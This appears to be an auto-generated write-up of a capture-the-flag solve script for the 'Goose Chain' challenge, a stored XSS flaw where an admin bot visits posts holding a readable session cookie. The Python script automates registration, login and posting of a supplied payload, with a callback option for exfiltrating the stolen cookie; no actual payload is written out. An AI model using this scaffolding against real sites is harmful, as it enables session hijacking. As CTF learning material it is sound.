# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F98885CC2B75C045`
> Repository: bysmaks/OzonCTF-2026
> Original path: misc/goose-chain/solve/exploit.py
> Source: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/misc/goose-chain/solve/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** OzonCTF 2026
**Difficulty:** 

## Description

Goose Chain CTF Exploit — Stored XSS Test

Vulnerability: post content rendered via | safeHTML (no escaping),
admin bot visits posts with admin session cookie, HttpOnly=false.

## Concept

Goose Chain CTF Exploit — Stored XSS Test

Vulnerability: post content rendered via | safeHTML (no escaping),
admin bot visits posts with admin session cookie, HttpOnly=false.

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous
- Python

## Tools

python

## Phases

### analysis: Review the documented script

Goose Chain CTF Exploit — Stored XSS Test

Vulnerability: post content rendered via | safeHTML (no escaping),
admin bot visits posts with admin session cookie, HttpOnly=false.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
Goose Chain CTF Exploit — Stored XSS Test

Vulnerability: post content rendered via | safeHTML (no escaping),
admin bot visits posts with admin session cookie, HttpOnly=false.
"""

import argparse
import requests
import time
import sys

def exploit_xss(target: str, callback: str, payload: str = "") -> None:
    s = requests.Session()
    ts = int(time.time())
    user = f"xss_{ts}"
    pw = "password123"

    # Register
    print(f"[*] Registering {user}")
    r = s.post(f"{target}/register", data={"username": user, "password": pw},
               allow_redirects=False)
    if r.status_code not in (303, 302, 200):
        print(f"[-] Register failed: {r.status_code}")
        return

    # Login
    print(f"[*] Logging in")
    r = s.post(f"{target}/login", data={"username": user, "password": pw},
               allow_redirects=True)
    if "session" not in s.cookies.get_dict():
        print("[-] Login failed")
        return

    # XSS payload (empty by default)
    if not payload:
        payload = ""

    print(f"[*] Creating XSS post with payload: {repr(payload)}")
    r = s.post(f"{target}/post/new", data={"title": "test", "content": payload},
               allow_redirects=True)

    # Grab the post id from the redirect URL
    post_id = r.url.rstrip("/").split("/")[-1] if r.url else "?"
    print(f"[*] Post created (id={post_id})")
    print(f"[*] Bot should visit within ~5s")
    print(f"[*] Post URL: {target}/post/{post_id}")

    if callback:
        print(f"[*] Callback URL: {callback}")
        print("[*] Waiting 15s for bot to trigger the XSS…")
        time.sleep(15)
    else:
        print("[*] No callback URL provided, skipping wait")

def main():
    parser = argparse.ArgumentParser(description="Goose Chain CTF Exploit (XSS only)")
    parser.add_argument("target", nargs="?", default="http://localhost:8080",
                        help="Target URL (default: http://localhost:8080)")
    parser.add_argument("-c", "--callback", default="",
                        help="Callback URL for XSS exfiltration (e.g. https://webhook.site/xxx)")
    parser.add_argument("-p", "--payload", default="",
                        help="Custom XSS payload (default: empty)")
    args = parser.parse_args()

    target = args.target.rstrip("/")

    print("=" * 60)
    print("  Goose Chain CTF Exploit (XSS Test)")
    print("=" * 60)

    print("\n── Stored XSS Test ──")
    exploit_xss(target, args.callback, args.payload)

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bysmaks/OzonCTF-2026`
- Path: `misc/goose-chain/solve/exploit.py`
- Commit: `22aac9853fdfd7b15458e4305df45b106a5b70d4`
- URL: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/misc/goose-chain/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
